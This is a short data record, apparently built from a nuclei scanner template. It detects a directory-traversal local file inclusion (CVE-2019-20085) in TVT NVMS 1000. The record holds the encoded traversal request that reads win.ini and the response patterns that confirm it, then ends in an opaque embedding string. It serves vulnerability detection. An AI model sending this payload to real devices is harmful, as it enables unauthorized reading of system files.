# Slot: b9b5e0c81de70cac
## Domain
security/nuclei/high

## Invariant
TVT NVMS 1000 - Local File Inclusion

## Context
tags: cve, cve2019, iot, lfi, kev, edb, packetstorm, tvt, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2019/CVE-2019-20085.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fwin.ini']

## Gate
- regex part=body values=['\\[(font|extension|file)s\\]'] cond=or
- status part=body values=[200] cond=or

## Embedding
8+kH9CLxCAoBAA74AAMM9P78BgAO/g34+gEO6AHBCPwFAgX39P32BvsJBQDs+Qn6DfIL8/MVCOsQB/8DCAjEEQ0F//v6AOwJ+ycICgUH7vPqCvvz+wf/FBX19vwTBfD4GfX9f+T+7gQXBvfs/wEFAxPwEPX+AAAT+QMe+ggJDhYGE/UVBvb/Bw7wAe8E//b4BBjvCQDn/RfqCQYCDArtFQnuAzDu1vwHB/f3/BD0AQf0C+0R8vX8Cv707v4B+PH99QcRBgj3ENcpB/8W3+761QHzAv0IB+T37REf+PsL6ZkADgn38P0K9wAQBevXCAkG/fcQ+wLuAxT4J/wK6wwUCOQE7v0lEg3sA/PeEPYM/g/3/wYECyP78gINAQr+6fAYAgz9HPwBGwUF/wcDB/sBAAAHAgYWAQYUCv7z/QYOBqIHCwX5AQLr6gv+Bf7o+xEcBBHzAQI5CO4K6wsFAPwEBgEACg36//TvC+sB9+v96ATwAQD+/hYSFfPyBg3xAg/z

## Metadata
- source: marked
- severity: high
